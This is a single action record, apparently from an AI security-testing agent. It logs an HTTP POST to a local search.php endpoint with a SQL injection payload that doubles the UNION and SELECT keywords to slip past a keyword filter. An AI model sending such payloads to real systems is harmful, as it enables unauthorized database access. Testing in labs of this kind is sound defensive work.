# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect filtered or different response to determine if double-write bypasses UNION/SELECT filter","directly_call_identifier":"union_double_write_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' UNUNIONION SELSELECTECT 1-- ","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"next_movements":[{"id":"union_filter_bypass","op":"doing"}]}
```

